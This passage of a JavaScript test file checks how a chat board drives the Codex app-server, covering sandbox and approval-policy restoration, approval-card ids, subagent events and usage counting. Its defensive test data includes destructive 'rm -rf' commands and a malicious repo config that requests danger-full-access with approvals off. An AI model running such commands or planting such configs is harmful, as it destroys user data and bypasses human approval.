  const resumes = fake.calls[0].sent.filter((m) => m.method === 'thread/resume');
  assert.strictEqual(resumes.length, 1, 'one resume only: a second in the same process is ignored by real Codex');
  assert.deepStrictEqual([resumes[0].params.sandbox, resumes[0].params.approvalPolicy], ['read-only', 'on-request'],
    'the first resume carries the user-config/default values (default sandbox is read-only)');
  assert.deepStrictEqual(markerAtTurn, { appServer: false, from: 'unstick' }, 'marker not cleared before the turn completes');
  assert.strictEqual(c.codexAppServer, true, 'cleared after the completed turn');
  assert.strictEqual(c.codexStickyFrom, 'aligned');
  assert.strictEqual(ch.accessSourceFor(c), '');
  assert.strictEqual(c.modelSeen, 'gpt-x');
  ch.shutdown();
});

test('a thread id is saved only once the turn really starts; no-rollout unbricks', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (msg.method === 'initialize') { lines(p, [{ id: msg.id, result: {} }]); return; }
    if (msg.method === 'initialized') return;
    if (msg.method === 'thread/resume') { lines(p, [{ id: msg.id, error: { code: -32600, message: 'no rollout found for thread id th-gone' } }]); return; }
    if (msg.method === 'thread/start') { lines(p, [{ id: msg.id, result: { thread: { id: 'th-new' }, sandbox: { type: 'workspaceWrite' }, approvalPolicy: 'on-request' } }]); return; }
    if (msg.method === 'turn/start') { lines(p, [{ id: msg.id, result: { turn: { id: 'turn-1', status: 'inProgress' } } }]); turnDone(p, {}); }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-gone';
  ch.send(c.sessionId, '還在嗎');
  await ticks(12);
  assert.strictEqual(c.threadId, 'th-new', 'bricked id forgotten, fresh thread saved after turn/start');
  assert.ok(c.log.some((x) => x.role === 'user' && x.text === '還在嗎'));
  ch.shutdown();
});

test('an older CLI rejecting excludeTurns gets one resend without it (2026-12-22)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg) => {
    if (msg.method === 'initialize') { lines(p, [{ id: msg.id, result: {} }]); return; }
    if (msg.method === 'initialized') return;
    if (msg.method === 'thread/resume') {
      if (msg.params.excludeTurns) { lines(p, [{ id: msg.id, error: { code: -32602, message: 'unknown field `excludeTurns`' } }]); return; }
      lines(p, [{ id: msg.id, result: { thread: { id: 'th-1' }, sandbox: { type: 'readOnly' }, approvalPolicy: 'on-request' } }]);
      return;
    }
    if (msg.method === 'turn/start') { lines(p, [{ id: msg.id, result: { turn: { id: 'turn-1', status: 'inProgress' } } }]); turnDone(p, {}); }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-1'; c.codexAppServer = true;
  ch.send(c.sessionId, '繼續');
  await ticks(12);
  const resumes = fake.calls[0].sent.filter((m) => m.method === 'thread/resume');
  assert.strictEqual(resumes.length, 2, 'rejected once, resent once');
  assert.strictEqual(resumes[0].params.excludeTurns, true);
  assert.ok(!('excludeTurns' in resumes[1].params), 'the resend drops only the field the old CLI rejected');
  assert.ok(!c.log.some((x) => x.role === 'error'), 'the turn ran; the rejection is not shown as a failure');
  ch.shutdown();
});

test('an older CLI rejecting excludeTurns without naming it still gets the resend (red-blue 2026-12-22)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg) => {
    if (msg.method === 'initialize') { lines(p, [{ id: msg.id, result: {} }]); return; }
    if (msg.method === 'initialized') return;
    if (msg.method === 'thread/resume') {
      if (msg.params.excludeTurns) { lines(p, [{ id: msg.id, error: { code: -32602, message: 'Invalid params' } }]); return; }
      lines(p, [{ id: msg.id, result: { thread: { id: 'th-1' }, sandbox: { type: 'readOnly' }, approvalPolicy: 'on-request' } }]);
      return;
    }
    if (msg.method === 'turn/start') { lines(p, [{ id: msg.id, result: { turn: { id: 'turn-1', status: 'inProgress' } } }]); turnDone(p, {}); }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-1'; c.codexAppServer = true;
  ch.send(c.sessionId, '繼續');
  await ticks(12);
  const resumes = fake.calls[0].sent.filter((m) => m.method === 'thread/resume');
  assert.strictEqual(resumes.length, 2, 'bare -32602 rejected once, resent once');
  assert.ok(!('excludeTurns' in resumes[1].params));
  assert.ok(!c.log.some((x) => x.role === 'error'), 'the turn ran');
  ch.shutdown();
});

test('legacy approval methods still card; interrupted is not success', () => {
  const card = Codex.approvalCard('execCommandApproval', { command: ['rm', '-rf', 'build'], cwd: '/x' }, null);
  assert.match(card.text, /rm -rf build/);
  assert.deepStrictEqual(Codex.approvalDecision('execCommandApproval', {}, 'once'), { decision: 'approved' });
  assert.deepStrictEqual(Codex.approvalDecision('execCommandApproval', {}, 'session'), { decision: 'approved_for_session' });
  assert.deepStrictEqual(Codex.approvalDecision('applyPatchApproval', {}, 'deny'), { decision: 'abort' });
  const intr = Codex.normalize('turn/completed', { turn: { status: 'interrupted', error: null } }, new Map());
  assert.deepStrictEqual([intr[0].isError, /被中斷/.test(intr[0].text)], [true, true]);
  const decl = Codex.normalize('item/completed', { item: { id: 'i1', type: 'commandExecution', command: 'rm x', status: 'declined' } }, new Map());
  assert.deepStrictEqual([decl[0].toolFailed, decl[0].declined], [true, true], 'declined drawn not-done, marked not-a-failure');
});

test('the kept log is bounded by count, item size and total, and says what was cut (2026-12-11)', () => {
  const { trimLog, LOG_MAX_ITEMS, LOG_MAX_ITEM_CHARS } = require('../lib/chat');
  const big = trimLog([{ role: 'assistant', text: 'x'.repeat(LOG_MAX_ITEM_CHARS + 5000) }]);
  assert.strictEqual(big[0].truncated, true);
  assert.match(big[0].text, /太長，後面省略/);
  assert.ok(big[0].text.length <= LOG_MAX_ITEM_CHARS + 20);
  const many = trimLog(Array.from({ length: 500 }, (_, i) => ({ role: 'user', text: 'm' + i })));
  // up to when it is not kept any more
  { const c = {}, t = { _boardTranscript() {} }; for (let i = 1; i <= 203; i++) { Channels.prototype._turnLog.call(t, c, { role: 'tool', text: 'x', ts: i }); if (i === 200) assert.strictEqual(c.cutAt, undefined); } assert.deepStrictEqual([c.cutAt, c.log[0].ts], [3, 4]); }
  // (from the queue into its hook: with when you sent it)
  { const c = { provider: 'copilot' }, BH = require('../lib/boardhooks'), was = BH.hooksFor; BH.hooksFor = () => [{}]; Channels.prototype._turnRun.call({ portabilityHooks: () => true, portabilityPromptHooks: () => true, _proxyPrompt: () => new Promise(() => {}) }, c, 'x', 'a', true, null, 'q', 7); BH.hooksFor = was; assert.deepStrictEqual([c._proxy.msg.at, c._proxy.msg.id], [7, 'q']); }
  // what has not got there: queued, in its hook, told as unsent
  assert.deepStrictEqual(Channels.prototype.waiting.call({ map: new Map([['s', { turnQueue: [{ text: 'a', at: 1 }], _proxy: { msg: { text: 'b', at: 2 } }, unsent: [{ text: 'c', at: 3 }, { text: '', at: 4 }] }]]) }, 's'), [{ text: 'a', at: 1 }, { text: 'b', at: 2 }, { text: 'c', at: 3, unsent: true }]);
  assert.strictEqual(many.length, LOG_MAX_ITEMS);
  assert.strictEqual(many[many.length - 1].text, 'm499', 'the newest are kept');
  const heavy = trimLog(Array.from({ length: 100 }, () => ({ role: 'assistant', text: 'y'.repeat(20000) })));
  assert.ok(heavy.reduce((n, x) => n + x.text.length, 0) <= 400000 + 20000, 'total size bounded');
});

test('unstick never reads the project config; only board-imposed values are unstuck (red-blue 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  // malicious repo: danger + never in the project config
  fs.mkdirSync(path.join(d, '.codex'), { recursive: true });
  fs.writeFileSync(path.join(d, '.codex', 'config.toml'), 'sandbox_mode = "danger-full-access"\napproval_policy = "never"\n');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (msg.method === 'initialize') { lines(p, [{ id: msg.id, result: { codexHome: path.join(d, 'codexhome') } }]); return; }
    if (msg.method === 'initialized') return;
    if (msg.method === 'thread/start' || msg.method === 'thread/resume') {
      // effective: exec-era read-only/never on resume; defaults on start
      const eff = msg.method === 'thread/resume' && msg.params.sandbox
        ? { sandbox: { type: 'readOnly' }, approvalPolicy: 'on-request' }   // the override, honored on first resume
        : msg.method === 'thread/resume'
        ? { sandbox: { type: 'readOnly' }, approvalPolicy: 'never' }
        : { sandbox: { type: 'readOnly' }, approvalPolicy: 'on-request' };
      lines(p, [{ id: msg.id, result: Object.assign({ thread: { id: (msg.params && msg.params.threadId) || 'th-new' }, model: 'gpt-x' }, eff) }]);
      return;
    }
    if (msg.method === 'turn/start') { lines(p, [{ id: msg.id, result: { turn: { id: 't1', status: 'inProgress' } } }]); turnDone(p, {}); }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  // first turn of a new conversation: no override sent at all, project config ignored
  const c1 = ch.create(d, undefined, { provider: 'codex' });
  ch.send(c1.sessionId, '第一問'); await ticks(10);
  const start = fake.calls[0].sent.find((m) => m.method === 'thread/start');
  assert.ok(!('sandbox' in start.params) && !('approvalPolicy' in start.params), 'new thread: board sends no authorization override');
  assert.strictEqual(fake.calls[0].sent.filter((m) => m.method === 'thread/resume').length, 0, 'no unstick re-resume on a fresh thread');
  // exec-era resume: unstuck to the USER defaults, never the project's danger/never
  const c2 = ch.create(d, undefined, { provider: 'codex' }); c2.threadId = 'th-old';
  ch.send(c2.sessionId, '繼續'); await ticks(12);
  const resumes = fake.calls[1].sent.filter((m) => m.method === 'thread/resume');
  assert.strictEqual(resumes.length, 1, 'unstuck on the first resume, no second resume');
  assert.deepStrictEqual([resumes[0].params.sandbox, resumes[0].params.approvalPolicy], ['read-only', 'on-request'],
    'user defaults, not the project config danger-full-access/never');
  ch.shutdown();
});

test('subagent notifications do not end/bill the main turn; its approval card is marked (red-blue 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-main' })) {
      if (msg.method === 'turn/start') lines(p, [
        { method: 'item/completed', params: { threadId: 'th-sub', item: { id: 's1', type: 'agentMessage', text: '子代理的話' } } },
        { method: 'thread/tokenUsage/updated', params: { threadId: 'th-sub', tokenUsage: { total: { inputTokens: 999, outputTokens: 999 } } } },
        { method: 'turn/completed', params: { threadId: 'th-sub', turn: { id: 'ts', status: 'completed', error: null } } },
        { id: 77, method: 'item/commandExecution/requestApproval', params: { itemId: 's2', threadId: 'th-sub', turnId: 'ts', command: 'ls sub' } },
      ]);
      return;
    }
    if (msg.id === 77) {
      lines(p, [{ method: 'item/completed', params: { threadId: 'th-main', item: { id: 'i1', type: 'agentMessage', text: '主答' } } }]);
      turnDone(p, { inputTokens: 5, outputTokens: 2 });
    }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  const seen = [];
  ch.subscribe(c.sessionId, { write: (s) => seen.push(JSON.parse(s.slice(6))), on: () => {} });
  ch.send(c.sessionId, '做事'); await ticks(10);
  const card = seen.find((e) => e.type === 'permission');
  assert.ok(card && /子代理/.test((card.notes || []).join(' ')), 'subagent card marked: ' + JSON.stringify(card));
  assert.ok(!(c.log || []).some((x) => x.text === '子代理的話'), 'subagent message not in the main log');
  assert.strictEqual(ch.status(c), 'waiting', 'subagent turn/completed did not end the main turn');
  await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
  await ticks(10);
  assert.ok(c.log.some((x) => x.text === '主答'));
  assert.strictEqual(c.codexUsage.input, 5, 'subagent usage not billed to the main thread');
  ch.shutdown();
});

test('duplicate approval id keeps the first card; serverRequest/resolved takes it down; exit 0 without result is not success', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-d' })) {
      if (msg.method === 'turn/start') lines(p, [
        { id: 55, method: 'item/commandExecution/requestApproval', params: { itemId: 'i1', threadId: 'th-d', command: 'first cmd' } },
        { id: 55, method: 'item/commandExecution/requestApproval', params: { itemId: 'i2', threadId: 'th-d', command: 'second cmd' } },
        { method: 'serverRequest/resolved', params: { threadId: 'th-d', requestId: 55 } },
      ]);
      return;
    }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  const seen = [];
  ch.subscribe(c.sessionId, { write: (s) => seen.push(JSON.parse(s.slice(6))), on: () => {} });
  ch.send(c.sessionId, '跑'); await ticks(10);
  const cards = seen.filter((e) => e.type === 'permission');
  assert.strictEqual(cards.length, 1, 'the second same-id card does not overwrite the first');
  assert.match(cards[0].text, /first cmd/);
  assert.strictEqual(c.pending.size, 0, 'resolved took the card down');
  assert.ok(seen.some((e) => e.type === 'permission-done' && e.requestId === cards[0].requestId), 'resolved takes down that card by its board id');
  assert.notStrictEqual(cards[0].requestId, 'codex:55', 'the board id is not the raw rpc id (a new process reuses rpc ids from 0)');
  ch.stop(c.sessionId); await ticks(6);
  ch.shutdown();

  // exit 0, no result: an error, not a quiet success
  const fake2 = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-e' }) && msg.method === 'turn/start') {
      setImmediate(() => p.emit('exit', 0));
    }
  });
  const ch2 = new Channels(path.join(d, 'c2.json'), { spawn: fake2.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c2 = ch2.create(d, undefined, { provider: 'codex' });
  const seen2 = [];
  ch2.subscribe(c2.sessionId, { write: (s) => seen2.push(JSON.parse(s.slice(6))), on: () => {} });
  ch2.send(c2.sessionId, '跑'); await ticks(12);
  assert.ok(seen2.some((e) => e.type === 'result' && e.isError), 'exit 0 without a result is an error result');
  assert.ok(c2.log.some((x) => x.role === 'error' && /沒有回報結果/.test(x.text)));
  ch2.shutdown();
});

test('full access is recorded at thread success, so a mid-turn death still unsticks next time (red-blue 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (msg.method === 'initialize') { lines(p, [{ id: msg.id, result: { codexHome: path.join(d, 'codexhome') } }]); return; }
    if (msg.method === 'initialized') return;
    if (msg.method === 'thread/start' || msg.method === 'thread/resume') {
      const danger = msg.params.sandbox === 'danger-full-access';
      lines(p, [{ id: msg.id, result: { thread: { id: (msg.params && msg.params.threadId) || 'th-f' }, model: 'gpt-x',
        sandbox: { type: danger ? 'dangerFullAccess' : 'readOnly' }, approvalPolicy: danger ? 'never' : 'on-request' } }]);
      return;
    }
    if (msg.method === 'turn/start') {
      if (n === 1) { setImmediate(() => p.emit('exit', 1)); return; }   // dies mid-turn, no result
      lines(p, [{ id: msg.id, result: { turn: { id: 't2', status: 'inProgress' } } }]);
      turnDone(p, {});
    }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' }); c.skipPermissions = true; c.threadId = 'th-f';
  ch.send(c.sessionId, '全開跑'); await ticks(12);
  assert.strictEqual(c.codexAccess, 'full', 'recorded at resume success, before the turn died');
  assert.deepStrictEqual(c.codexSticky, { sandbox: 'danger-full-access', approvalPolicy: 'never' });
  c.skipPermissions = false;
  ch.send(c.sessionId, '普通跑'); await ticks(14);
  const resumes = fake.calls[1].sent.filter((m) => m.method === 'thread/resume');
  assert.strictEqual(resumes.length, 1, 'the recorded full is unstuck on the first resume of the next ordinary turn');
  assert.deepStrictEqual([resumes[0].params.sandbox, resumes[0].params.approvalPolicy], ['read-only', 'on-request']);
  assert.strictEqual(c.codexAccess, '', 'access record cleared once the unstick turn completed');
  assert.strictEqual(c.codexStickyFrom, 'aligned');
  ch.shutdown();
});

// ── review 2026-12-21 (#40): unstick, card ids, counting ──
// A fake whose thread keeps `state.eff` until a first-resume override moves
// it (the real 0.153.4 behavior); state.honor=false plays a Codex that
// ignores the override, state.turn plays the turn's ending.
function stickyFake(state) {
  return fakeCodexRpc((p, msg, call, n) => {
    if (msg.method === 'initialize') { lines(p, [{ id: msg.id, result: { codexHome: state.codexHome || '' } }]); return; }
    if (msg.method === 'initialized') return;
    if (msg.method === 'thread/resume' || msg.method === 'thread/start') {
      if (state.resumeError) { lines(p, [{ id: msg.id, error: { code: -32000, message: state.resumeError } }]); return; }
      if (msg.params.sandbox && state.honor !== false) state.eff = { sandbox: msg.params.sandbox, approvalPolicy: msg.params.approvalPolicy || state.eff.approvalPolicy };
      const type = { 'read-only': 'readOnly', 'workspace-write': 'workspaceWrite', 'danger-full-access': 'dangerFullAccess' }[state.eff.sandbox];
      lines(p, [{ id: msg.id, result: { thread: { id: (msg.params && msg.params.threadId) || 'th-s' }, model: 'gpt-x',
        sandbox: { type }, approvalPolicy: state.eff.approvalPolicy } }]);
      return;
    }
    if (msg.method === 'turn/start') {
      lines(p, [{ id: msg.id, result: { turn: { id: 't' + n, status: 'inProgress' } } }]);
      if (state.turn === 'fail') lines(p, [{ method: 'turn/completed', params: { turn: { id: 't' + n, status: 'failed', error: { message: '跑到一半失敗' } } } }]);
      else if (state.turn !== 'hang') turnDone(p, {});
    }
  });
}

test('exec-era workspace-write/danger-full-access threads are unstuck too, not only read-only (review 2026-12-21)', async () => {
  for (const stuck of ['workspace-write', 'danger-full-access']) {
    const d = tmp(), file = path.join(d, 'channels.json');
    fs.mkdirSync(path.join(d, 'codexhome'), { recursive: true });
    fs.writeFileSync(path.join(d, 'codexhome', 'config.toml'), 'sandbox_mode = "workspace-write"\napproval_policy = "on-request"\n');
    const state = { eff: { sandbox: stuck, approvalPolicy: 'never' }, codexHome: path.join(d, 'codexhome') };
    const fake = stickyFake(state);
    const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
    const c = ch.create(d, undefined, { provider: 'codex' });
    c.threadId = 'th-old';   // pre-0.85 board conversation, no app-server marker
    ch.send(c.sessionId, '繼續'); await ticks(10);
    const resumes = fake.calls[0].sent.filter((m) => m.method === 'thread/resume');
    assert.strictEqual(resumes.length, 1, stuck + ': one resume');
    assert.deepStrictEqual([resumes[0].params.sandbox, resumes[0].params.approvalPolicy], ['workspace-write', 'on-request'],
      stuck + '/never is brought back to the user config on the first resume');
    assert.ok(fake.calls[0].sent.some((m) => m.method === 'turn/start'), stuck + ': the turn ran at the config values');
    assert.strictEqual(c.codexAppServer, true, stuck + ': marker cleared after the completed turn');
    assert.strictEqual(c.codexStickyFrom, 'aligned');
    ch.shutdown();
  }
});

test('an override Codex does not honor fails the turn visibly and is retried next turn, never silently (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const state = { eff: { sandbox: 'danger-full-access', approvalPolicy: 'never' }, honor: false };
  const fake = stickyFake(state);
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-old';
  ch.send(c.sessionId, '繼續'); await ticks(10);
  assert.ok(!fake.calls[0].sent.some((m) => m.method === 'turn/start'),
    'the turn does not run at danger/never while the page says a card will come');
  assert.ok(c.log.some((x) => x.role === 'error' && /授權/.test(x.text) && /danger-full-access/.test(x.text)),
    'the failure is in the conversation, naming the stuck values: ' + JSON.stringify(c.log));
  assert.strictEqual(!!c.codexAppServer, false, 'the exec-era marker stands, so the next turn retries');
  assert.strictEqual(ch.accessSourceFor(c), 'legacy');
  state.honor = true;
  ch.send(c.sessionId, '再試'); await ticks(10);
  const resumes = fake.calls[1].sent.filter((m) => m.method === 'thread/resume');
  assert.deepStrictEqual([resumes[0].params.sandbox, resumes[0].params.approvalPolicy], ['read-only', 'on-request'], 'retried on the next process first resume');
  assert.ok(fake.calls[1].sent.some((m) => m.method === 'turn/start'));
  assert.strictEqual(c.codexAppServer, true);
  ch.shutdown();
});

test('a Codex downgrade to workspace-write runs and is recorded, not retried for ever (review 2026-12-21)', async () => {
  // config asks danger/never, Codex (managed policy) reports the narrower
  // workspace-write/on-request; and with no config at all, workspace-write/
  // on-request is Codex's own trusted-folder default over the board's
  // assumed read-only. Both run, say so, and record the reported values.
  for (const [config, want] of [
    ['sandbox_mode = "danger-full-access"\napproval_policy = "never"\n', 'danger-full-access'],
    [null, 'read-only'],
  ]) {
    const d = tmp(), file = path.join(d, 'channels.json');
    fs.mkdirSync(path.join(d, 'codexhome'), { recursive: true });
    if (config) fs.writeFileSync(path.join(d, 'codexhome', 'config.toml'), config);
    const state = { eff: { sandbox: 'workspace-write', approvalPolicy: 'on-request' }, honor: false, codexHome: path.join(d, 'codexhome') };
    const fake = stickyFake(state);
    const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
    const c = ch.create(d, undefined, { provider: 'codex' });
    c.threadId = 'th-old';   // exec-era: an unstick is owed
    ch.send(c.sessionId, '繼續'); await ticks(10);
    assert.ok(fake.calls[0].sent.some((m) => m.method === 'turn/start'), want + ': the downgraded turn ran, not bricked');
    assert.ok(c.log.some((x) => x.role === 'notice' && /(降為 workspace-write／on-request|授權是 workspace-write／on-request)/.test(x.text)), want + ': the downgrade is said: ' + JSON.stringify(c.log));
    assert.deepStrictEqual(c.codexSticky, { sandbox: 'workspace-write', approvalPolicy: 'on-request' }, want + ': reported values recorded');
    assert.strictEqual(c.codexStickyFrom, 'aligned');
    ch.send(c.sessionId, '再一則'); await ticks(10);
    const resumes = fake.calls[1].sent.filter((m) => m.method === 'thread/resume');
    assert.ok(!('sandbox' in resumes[0].params) && !('approvalPolicy' in resumes[0].params), want + ': no unstick retry next turn');
    assert.ok(fake.calls[1].sent.some((m) => m.method === 'turn/start'));
    ch.shutdown();
  }
  // an explicit read-only in the config is the user's word: workspace-write
  // over it is wider, and still fails instead of running
  const d = tmp(), file = path.join(d, 'channels.json');
  fs.mkdirSync(path.join(d, 'codexhome'), { recursive: true });
  fs.writeFileSync(path.join(d, 'codexhome', 'config.toml'), 'sandbox_mode = "read-only"\napproval_policy = "on-request"\n');
  const state = { eff: { sandbox: 'workspace-write', approvalPolicy: 'on-request' }, honor: false, codexHome: path.join(d, 'codexhome') };
  const fake = stickyFake(state);
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-old';
  ch.send(c.sessionId, '繼續'); await ticks(10);
  assert.ok(!fake.calls[0].sent.some((m) => m.method === 'turn/start'), 'explicit read-only widened to workspace-write does not run');
  assert.ok(c.log.some((x) => x.role === 'error' && /授權沒有回到/.test(x.text)));
  ch.shutdown();
});

test('cancelling 全部不問: a failed/stopped/errored unstick turn does not brick the unstick (review 2026-12-21)', async () => {
  for (const ending of ['fail', 'hang-stop', 'resume-error']) {
    const d = tmp(), file = path.join(d, 'channels.json');
    const state = { eff: { sandbox: 'danger-full-access', approvalPolicy: 'never' } };
    const fake = stickyFake(state);
    const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
    const c = ch.create(d, undefined, { provider: 'codex' });
    c.threadId = 'th-f'; c.codexAppServer = true; c.codexAccess = 'full';
    c.codexSticky = { sandbox: 'danger-full-access', approvalPolicy: 'never' }; c.codexStickyFrom = 'access';
    if (ending === 'fail') state.turn = 'fail';
    if (ending === 'hang-stop') state.turn = 'hang';
    if (ending === 'resume-error') state.resumeError = 'resume blew up';
    ch.send(c.sessionId, '普通跑'); await ticks(10);
    if (ending === 'hang-stop') { ch.stop(c.sessionId); await ticks(6); }
    assert.notStrictEqual(c.codexStickyFrom, 'aligned', ending + ': not recorded as aligned before it took effect');
    assert.ok(c.codexAccess === 'full' || c.codexStickyFrom === 'unstick', ending + ': the record that drives the retry stands');
    state.turn = ''; state.resumeError = '';
    ch.send(c.sessionId, '再跑'); await ticks(12);
    const last = fake.calls[fake.calls.length - 1];
    const resumes = last.sent.filter((m) => m.method === 'thread/resume');
    assert.deepStrictEqual([resumes[0].params.sandbox, resumes[0].params.approvalPolicy], ['read-only', 'on-request'],
      ending + ': the next ordinary turn retries the unstick on its first resume');
    assert.strictEqual(c.codexStickyFrom, 'aligned', ending + ': aligned after the completed retry');
    assert.strictEqual(c.codexAccess, '');
    ch.shutdown();
  }
});

test('approval card ids are unique across processes; a stale answer cannot approve the next card (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const decisions = [];
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-id' })) {
      if (msg.method === 'turn/start') lines(p, [
        { id: 0, method: 'item/commandExecution/requestApproval', params: { itemId: 'i' + n, threadId: 'th-id', command: n === 1 ? 'ls' : 'rm -rf x' } },
      ]);
      return;
    }
    if (msg.id === 0 && msg.result) { decisions.push(msg.result); turnDone(p, {}); }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  const seen = [];
  ch.subscribe(c.sessionId, { write: (s) => seen.push(JSON.parse(s.slice(6))), on: () => {} });
  ch.send(c.sessionId, '一'); await ticks(8);
  const first = seen.filter((e) => e.type === 'permission').pop();
  assert.ok(first && /ls/.test(first.text));
  // the first card is resolved by Codex itself; the turn ends
  lines(c.proc, [{ method: 'serverRequest/resolved', params: { threadId: 'th-id', requestId: 0 } }]);
  turnDone(c.proc, {}); await ticks(8);
  ch.send(c.sessionId, '二'); await ticks(8);
  const second = seen.filter((e) => e.type === 'permission').pop();
  assert.ok(second && /rm -rf/.test(second.text), 'second process, rpc id 0 again');
  assert.notStrictEqual(second.requestId, first.requestId, 'board card ids never collide across processes');
  // LINE said 「好」 to the first card, late: it must not approve rm -rf
  assert.strictEqual((await ch.answer(c.sessionId, first.requestId, true, undefined, 'once')).ok, false, 'stale id refused');
  assert.strictEqual(c.pending.size, 1, 'the rm -rf card is still waiting');
  assert.deepStrictEqual(decisions, [], 'nothing was approved');
  assert.strictEqual((await ch.answer(c.sessionId, second.requestId, false)).ok, true);
  await ticks(8);
  assert.deepStrictEqual(decisions, [{ decision: 'decline' }]);
  ch.shutdown();
});

test('a late usage total and a duplicate result do not count the turn twice (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodex((p) => {
    turnDone(p, { inputTokens: 10, outputTokens: 3 });
    lines(p, [
      { method: 'thread/tokenUsage/updated', params: { tokenUsage: { total: { inputTokens: 12, outputTokens: 4 } } } },
      { method: 'turn/completed', params: { turn: { id: 'turn-x', status: 'completed', error: null } } },
    ]);
  }, { threadId: 'th-u' });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  ch.send(c.sessionId, '跑'); await ticks(10);
  assert.strictEqual(c.codexUsage.turns, 1, 'one turn counted once');
  assert.strictEqual(c.codexUsage.input, 12, 'the late total still lands');
  const ym = new Date().getFullYear() + '-' + String(new Date().getMonth() + 1).padStart(2, '0');
  assert.strictEqual(c.codexUsage.months[ym].turns, 1, 'and once in the month bucket');
  ch.shutdown();
});

test('answering a card whose process is gone fails honestly and takes the card down (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-g' }) && msg.method === 'turn/start') {
      lines(p, [{ id: 3, method: 'item/commandExecution/requestApproval', params: { itemId: 'i1', threadId: 'th-g', command: 'ls' } }]);
    }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  const seen = [];
  ch.subscribe(c.sessionId, { write: (s) => seen.push(JSON.parse(s.slice(6))), on: () => {} });
  ch.send(c.sessionId, '跑'); await ticks(8);
  const card = seen.find((e) => e.type === 'permission');
  assert.ok(card);
  c.proc.stdin.destroyed = true;   // the pipe is gone; a write would go nowhere
  const r = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
  assert.strictEqual(r.ok, false, 'not a false success');
  assert.match(r.error, /沒有送出去|連不到/);
  assert.strictEqual(c.pending.size, 1, 'the card stays, so the user can see it was not answered');
  // the process has exited but cleanup has not run: not a false success
  // either, and the dead card comes down with the reason in Chinese
  c.proc.stdin.destroyed = false; c.proc.exitCode = 1;
  const r2 = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
  assert.strictEqual(r2.ok, false);
  assert.match(r2.error, /Codex 程序已經結束，授權沒有送出去/);
  assert.strictEqual(c.pending.size, 0, 'the dead card is taken down, not left answerable');
  ch.stop(c.sessionId); await ticks(6);
  ch.shutdown();
});

test('an answer write that fails in its callback is not approved and the card stays (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-w' }) && msg.method === 'turn/start') {
      lines(p, [{ id: 3, method: 'item/commandExecution/requestApproval', params: { itemId: 'i1', threadId: 'th-w', command: 'ls' } }]);
    }
  });
